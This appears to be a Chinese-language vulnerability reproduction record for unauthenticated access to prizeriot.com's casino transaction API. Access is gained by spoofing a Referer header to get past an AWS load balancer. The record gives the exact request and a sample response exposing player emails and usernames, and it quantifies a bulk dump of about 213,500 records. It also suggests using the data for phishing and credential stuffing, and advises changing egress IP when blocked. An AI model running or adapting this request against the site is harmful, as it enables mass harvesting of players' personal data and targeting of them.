# prizeriot.com / api.<主域> 玩家后端 casino 交易流未授权读取
# 来源：task#55 / finding_id=390（finding_checks.verdict=verified，findings.status=confirmed）
# 复测：2026-11-07，本机 macOS arm64，curl --noproxy '*' 直连

## 前置条件
# 1) 能访问 https://api.<主域>:443
# 2) 无需 Cookie / Authorization / Token / 签名
# 3) 请求头 Referer 含主域子串（例：https://<主域>/），AWS ALB 仅按 Referer 子串放行
# 4) 建议 --noproxy '*' 直连；走平台代理可能落到不同 ALB 边缘得到不稳定结果

## 请求（最小复现）
GET /api/v1/casino/transactions?limit=3&pageNo=1 HTTP/2
Host: api.<主域>
Referer: https://<主域>/
User-Agent: Mozilla/5.0

# 无 Cookie / Authorization / x-geo-packet

## 响应（实测 HTTP 200，922B，字段已脱敏）
{
  "data": {
    "data": [
      {"casino_transaction_id":2903357,"casino_game_id":66660,"user_id":7875,
       "email":"<EMAIL>","casino_game_name":"Super Boosted Prizes: Hold & Win",
       "username":"<USERNAME>","action_type":"casino_win",
       "created_at":"2026-11-07T07:57:49.468Z","coin":"0.00","coin_type":"SC"},
      {"casino_transaction_id":2903356,"casino_game_id":66660,"user_id":7875,
       "email":"<EMAIL>","casino_game_name":"Super Boosted Prizes: Hold & Win",
       "username":"<USERNAME>","action_type":"casino_bet",
       "created_at":"2026-11-07T07:57:49.294Z","coin":"0.10","coin_type":"SC"}
    ],
    "totalPages": 71106
  },
  "errors": []
}

## 泄露字段清单（500 行样本，10 个字段 100% 出现）
# casino_transaction_id  交易主键（可推算总条数）
# casino_game_id / casino_game_name  游戏标识与名称
# user_id / email / username  玩家 PII（email 为明文）
# action_type  casino_bet | casino_win
# coin / coin_type  SC(社交币) / GC
# created_at  ISO8601 UTC，精确到毫秒

## 泄露规模（实测量化）
# limit=3   → totalPages=71106
# limit=500 → totalPages=427，500 行/页，134027B
# 推算全量 ≈ 213,500 条交易
# 时间跨度：最早页（pageNo=427）created_at = 2026-11-01T00:00:15Z，
#           最新页 created_at ≈ 2026-11-07T07:57Z ⇒ 约 6.5 天连续流
# limit 宽松：limit=1000 → 200/266547B；limit=5000 → 200/1361984B

## 判据
# ALB 层：不带 Referer → HTTP 403 + 118B（server: awselb/2.0）
# 后端层：带 Referer → HTTP 200 + application/json，data.data[] 非空且含 email/username
# 真数据判定：换 limit/pageNo 返回不同 casino_transaction_id 与递增/递减时间戳；
#            最深页可回溯到 2026-11-01，排除"静态假数据文件"

## 负控（重要：澄清接口能力边界）
# A) userId=<任意值> 一律 400，证明该查询参数存在 schema 校验但不可用：
#    GET /api/v1/casino/transactions?userId=13714&limit=10&pageNo=1
#    → 400 {"error":"RequestValidationError","code":1002,
#           "explanation":{"query":["data/userId must be number"]}}
#    （userId=13714 / 13714.0 / []=13714 / 7875 全部同样 400）
# B) user_id=13714 → 200，但返回仍是全局流（user_id 被忽略，样本用户非 13714）
#    ⇒ 该接口没有按用户定向查询能力，是纯全局信息泄露，不构成"读指定他人账户"的越权
# C) 无 Referer 基线：403 / 118B → 确认必须穿透 ALB 才谈得上业务层未授权

## 影响与边界
# - 成立：匿名批量获取全站玩家 email/username/user_id + 逐笔下注/中奖金额与时间
# - 可用于：玩家画像、活跃度/投注额筛选高价值目标、社工（邮箱→撞库/钓鱼）上游情报
# - 未成立：未取得任何会话/商户凭证，未触达资金操作面；
#   该接口只暴露 casino 流水，不含提现/代付参数、签名密钥或后台权限
# - 与同目标其他发现的关系：ALB Referer 子串绕过是入口跳板（见 kb 905）；
#   本条目是该跳板下的独立业务缺陷，不要与"仅绕过 ALB"混为一谈

## 失败常见原因
# 1) 仍然 403：Referer 缺主域子串；或出口 IP 被 ALB 封（118B 固定页 → 换出口）
# 2) 403 且 520B：另一套监听规则/另一 ALB 边缘，先做基线识别
# 3) 返回 HTML：打到前端 SPA 兜底，核对 Host 与 /api/v1 前缀
# 4) 200 但 data.data 为空：pageNo 超 totalPages，或该环境无数据（dev/prod 不同库）
# 5) 想按 userId 精确取某人流水：此接口不支持，别在此耗时
